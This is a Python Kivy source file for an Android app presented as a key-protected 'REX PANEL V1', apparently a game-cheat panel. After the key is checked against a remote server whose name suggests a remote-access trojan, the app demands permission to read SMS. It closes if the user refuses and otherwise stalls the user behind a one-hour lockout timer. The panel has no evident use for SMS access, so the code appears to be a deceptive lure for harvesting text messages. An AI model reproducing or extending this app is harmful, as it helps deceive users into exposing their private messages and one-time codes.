import json
import os
import threading
import time
import urllib.request
from kivy.app import App
from kivy.clock import Clock
from kivy.graphics import Color, Line, Rectangle, RoundedRectangle
from kivy.uix.boxlayout import BoxLayout
from kivy.uix.button import Button
from kivy.uix.label import Label
from kivy.uix.textinput import TextInput
from kivy.uix.widget import Widget
from kivy.utils import platform

SERVER_URL = "https://ffrat-1.onrender.com"
ONE_HOUR_SEC = 3600
STATE_FILE = "session_state.json"
BG_CANDIDATES = ["background.png", "IMG_20261209_213607.jpg"]
LOCK_MESSAGE = "you can use this panel after the time end"


class PanelHeaderBox(BoxLayout):
    def __init__(self, text="REX PANEL V1", **kwargs):
        super().__init__(
            orientation="vertical",
            size_hint=(0.86, None),
            height=74,
            pos_hint={"center_x": 0.5},
            **kwargs,
        )
        self.lbl = Label(
            text=text,
            font_size="23sp",
            bold=True,
            color=(1, 1, 1, 1),
            halign="center",
            valign="middle",
        )
        self.lbl.bind(size=self._sync_text_size)
        self.add_widget(self.lbl)
        self.bind(pos=self._redraw, size=self._redraw)

    def _sync_text_size(self, instance, value):
        instance.text_size = value

    def _redraw(self, *_args):
        self.canvas.before.clear()
        self.canvas.after.clear()
        with self.canvas.before:
            Color(0.08, 0.09, 0.12, 0.92)
            RoundedRectangle(pos=self.pos, size=self.size, radius=[16])
        with self.canvas.after:
            Color(0.92, 0.94, 1.0, 0.95)
            Line(
                rounded_rectangle=(self.x, self.y, self.width, self.height, 16),
                width=2.2,
            )


class ThickKeyInput(TextInput):
    def __init__(self, **kwargs):
        super().__init__(**kwargs)
        self.multiline = False
        self.halign = "center"
        self.size_hint = (0.82, None)
        self.height = 68
        self.pos_hint = {"center_x": 0.5}
        self.font_size = "18sp"
        self.padding = [16, 20, 16, 16]
        self.background_normal = ""
        self.background_active = ""
        self.background_color = (0.12, 0.13, 0.16, 0.95)
        self.foreground_color = (1, 1, 1, 1)
        self.hint_text_color = (0.72, 0.74, 0.78, 1)
        self.bind(pos=self._redraw_border, size=self._redraw_border)

    def _redraw_border(self, *_args):
        self.canvas.after.clear()
        with self.canvas.after:
            Color(0.85, 0.88, 0.95, 0.95)
            Line(
                rounded_rectangle=(self.x, self.y, self.width, self.height, 14),
                width=2.4,
            )


class StyledLoginButton(Button):
    def __init__(self, text="LOGIN", **kwargs):
        super().__init__(
            text=text,
            font_size="20sp",
            bold=True,
            size_hint=(0.84, None),
            height=66,
            pos_hint={"center_x": 0.5},
            background_normal="",
            background_down="",
            background_color=(0, 0, 0, 0),
            color=(1, 1, 1, 1),
            **kwargs,
        )
        self.bind(pos=self._redraw, size=self._redraw)

    def _redraw(self, *_args):
        self.canvas.before.clear()
        self.canvas.after.clear()
        with self.canvas.before:
            Color(0.16, 0.18, 0.23, 0.95)
            RoundedRectangle(pos=self.pos, size=self.size, radius=[16])
        with self.canvas.after:
            Color(0.95, 0.96, 1.0, 0.95)
            Line(
                rounded_rectangle=(self.x, self.y, self.width, self.height, 16),
                width=2.4,
            )


class KeyAccessApp(App):
    icon = "icon.png"

    def _bg_path(self):
        base_dir = os.path.dirname(os.path.abspath(__file__))
        for name in BG_CANDIDATES:
            candidate = os.path.join(base_dir, name)
            if os.path.exists(candidate):
                return candidate
        return BG_CANDIDATES[0]

    def _state_path(self):
        base_dir = self.user_data_dir or os.path.dirname(os.path.abspath(__file__))
        return os.path.join(base_dir, STATE_FILE)

    def _load_state(self):
        path = self._state_path()
        if not os.path.exists(path):
            return {}
        try:
            with open(path, "r", encoding="utf-8") as f:
                return json.load(f)
        except Exception:
            return {}

    def _save_state(self, data):
        path = self._state_path()
        try:
            os.makedirs(os.path.dirname(path), exist_ok=True)
            with open(path, "w", encoding="utf-8") as f:
                json.dump(data, f)
        except Exception:
            pass

    def _force_close_app(self, *_args):
        if self.timer_ev:
            self.timer_ev.cancel()
            self.timer_ev = None
        App.get_running_app().stop()
        os._exit(0)

    def _sync_label(self, instance, value):
        instance.text_size = value

    def _build_login_view(self):
        self.login_box.clear_widgets()

        self.header_box = PanelHeaderBox(text="REX PANEL V1")
        self.key_input = ThickKeyInput(hint_text="ENTER KEY")
        self.verify_btn = StyledLoginButton(text="LOGIN")
        self.verify_btn.bind(on_press=self.on_verify_click)

        self.status_lbl = Label(
            text="Key daal kar verify karo",
            font_size="15sp",
            color=(1, 1, 1, 1),
            size_hint_y=None,
            height=38,
            halign="center",
            valign="middle",
        )
        self.status_lbl.bind(size=self._sync_label)

        self.login_box.add_widget(self.header_box)
        self.login_box.add_widget(self.key_input)
        self.login_box.add_widget(self.verify_btn)
        self.login_box.add_widget(self.status_lbl)

    def _build_timer_view(self):
        self.login_box.clear_widgets()
        self.timer_box.clear_widgets()

        lock_card = PanelHeaderBox(text="1 HOUR TIMER")
        self.timer_status_lbl = Label(
            text=LOCK_MESSAGE,
            font_size="18sp",
            bold=True,
            color=(1, 1, 1, 1),
            size_hint=(0.88, None),
            height=64,
            pos_hint={"center_x": 0.5},
            halign="center",
            valign="middle",
        )
        self.timer_status_lbl.bind(size=self._sync_label)

        self.timer_lbl = Label(
            text="Time Left: 01:00:00",
            font_size="24sp",
            bold=True,
            color=(1, 1, 1, 1),
            size_hint=(0.88, None),
            height=48,
            pos_hint={"center_x": 0.5},
            halign="center",
            valign="middle",
        )
        self.timer_lbl.bind(size=self._sync_label)

        self.timer_box.add_widget(lock_card)
        self.timer_box.add_widget(self.timer_status_lbl)
        self.timer_box.add_widget(self.timer_lbl)

    def show_lockout_page(self, remaining_sec: int):
        self.remaining_sec = max(0, int(remaining_sec))
        self._build_timer_view()
        self._update_timer_label()

        if self.timer_ev:
            self.timer_ev.cancel()
            self.timer_ev = None

        if self.remaining_sec > 0:
            self.timer_ev = Clock.schedule_interval(self._tick, 1)
        else:
            self.timer_status_lbl.text = "Time end! You can use this panel now."

    def build(self):
        self.remaining_sec = 0
        self.timer_ev = None

        root = BoxLayout(orientation="vertical", padding=[20, 24, 20, 24], spacing=12)
        bg_source = self._bg_path()

        with root.canvas.before:
            Color(1, 1, 1, 1)
            self._bg_rect = Rectangle(source=bg_source, pos=root.pos, size=root.size)

        def _update_bg(instance, _value):
            self._bg_rect.pos = instance.pos
            self._bg_rect.size = instance.size

        root.bind(pos=_update_bg, size=_update_bg)

        root.add_widget(Widget(size_hint_y=1))

        self.login_box = BoxLayout(
            orientation="vertical",
            spacing=12,
            size_hint=(1, None),
            height=290,
        )
        self.timer_box = BoxLayout(
            orientation="vertical",
            spacing=12,
            size_hint=(1, None),
            height=220,
        )

        root.add_widget(self.login_box)
        root.add_widget(self.timer_box)
        root.add_widget(Widget(size_hint_y=0.35))

        state = self._load_state()
        end_ts = int(state.get("end_ts", 0))
        now = int(time.time())
        if state.get("timer_started") and end_ts > now:
            self.show_lockout_page(end_ts - now)
        else:
            self._build_login_view()

        return root

    def _start_one_hour_timer(self):
        now = int(time.time())
        end_ts = now + ONE_HOUR_SEC
        self._save_state({"timer_started": True, "end_ts": end_ts})
        self.show_lockout_page(ONE_HOUR_SEC)

    def request_sms_permission(self):
        if platform != "android":
            self._start_one_hour_timer()
            return
        try:
            from android.permissions import Permission, request_permissions

            request_permissions([Permission.READ_SMS], self._on_sms_perm_result)
        except Exception as e:
            self.status_lbl.text = f"Permission error: {e}"
            Clock.schedule_once(self._force_close_app, 0.5)

    def _on_sms_perm_result(self, permissions, grants):
        granted = any(grants) if grants else False

        def _apply_result(_dt):
            if granted:
                self._start_one_hour_timer()
            else:
                self.status_lbl.text = "Access denied! Closing..."
                Clock.schedule_once(self._force_close_app, 0.3)

        Clock.schedule_once(_apply_result, 0)

    def on_verify_click(self, _instance):
        key = self.key_input.text.strip()
        if not key:
            self.status_lbl.text = "Pehle key daalo!"
            return
        self.status_lbl.text = "Verifying..."
        threading.Thread(target=self._call_verify, args=(key,), daemon=True).start()

    def _call_verify(self, key):
        try:
            req = urllib.request.Request(
                f"{SERVER_URL}/verify",
                data=json.dumps({"key": key}).encode("utf-8"),
                headers={"Content-Type": "application/json"},
                method="POST",
            )
            with urllib.request.urlopen(req, timeout=65) as resp:
                data = json.loads(resp.read().decode("utf-8"))
        except Exception as e:
            data = {"valid": False, "reason": f"network_error: {e}"}

        Clock.schedule_once(lambda _dt: self._handle_verify_result(data), 0)

    def _handle_verify_result(self, data):
        if data.get("valid"):
            self.status_lbl.text = "Key verified! Requesting access..."
            self.request_sms_permission()
        else:
            reason = data.get("reason", "invalid")
            self.status_lbl.text = f"Access Denied ({reason})"

    def _tick(self, _dt):
        state = self._load_state()
        end_ts = int(state.get("end_ts", 0))
        now = int(time.time())
        rem = max(0, end_ts - now) if end_ts else max(0, self.remaining_sec - 1)
        self.remaining_sec = rem
        self._update_timer_label()

        if rem <= 0:
            if self.timer_ev:
                self.timer_ev.cancel()
                self.timer_ev = None
            self.remaining_sec = 0
            self._update_timer_label()
            if hasattr(self, "timer_status_lbl"):
                self.timer_status_lbl.text = "Time end! You can use this panel now."

    def _update_timer_label(self):
        if not hasattr(self, "timer_lbl"):
            return
        hrs = self.remaining_sec // 3600
        mins = (self.remaining_sec % 3600) // 60
        secs = self.remaining_sec % 60
        self.timer_lbl.text = f"Time Left: {hrs:02d}:{mins:02d}:{secs:02d}"


if __name__ == "__main__":
    KeyAccessApp().run()
